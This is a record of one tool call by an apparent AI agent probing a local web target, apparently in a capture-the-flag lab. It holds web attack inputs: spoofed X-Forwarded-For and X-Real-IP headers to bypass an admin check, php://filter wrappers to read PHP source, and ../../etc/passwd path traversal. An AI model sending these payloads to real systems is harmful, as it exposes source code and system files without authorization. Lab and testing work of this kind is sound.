# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, identify if /admin/ returns different content with X-Forwarded-For header or if php wrappers produce non-baseline responses","directly_call_identifier":"admin_bypass_and_php_wrapper","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32780","concurrent":5,"delay-seconds":0,"headers":"X-Forwarded-For: 127.0.0.1\nX-Real-IP: 127.0.0.1\nReferer: http://127.0.0.1:32780/admin/","https":"auto","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_VKwn|\u003e\n/admin/\n/admin/index.php\n/admin/flag\n/admin/secret\n/admin/data\n/admin/backup\n/admin/test\n/admin/old\n/admin/hidden\n/admin/keys\n/admin/private\n/admin/config\n/about.php?file=php://filter/convert.base64-encode/resource=index.php\n/login.php?file=php://filter/convert.base64-encode/resource=index.php\n/contact.php?page=php://filter/convert.base64-encode/resource=index.php\n/home.php?page=../../etc/passwd\n/images/?file=../../etc/passwd\n\u003c|TOOL_PARAM_paths_END_VKwn|\u003e","redirect-times":0,"timeout":10}}
```

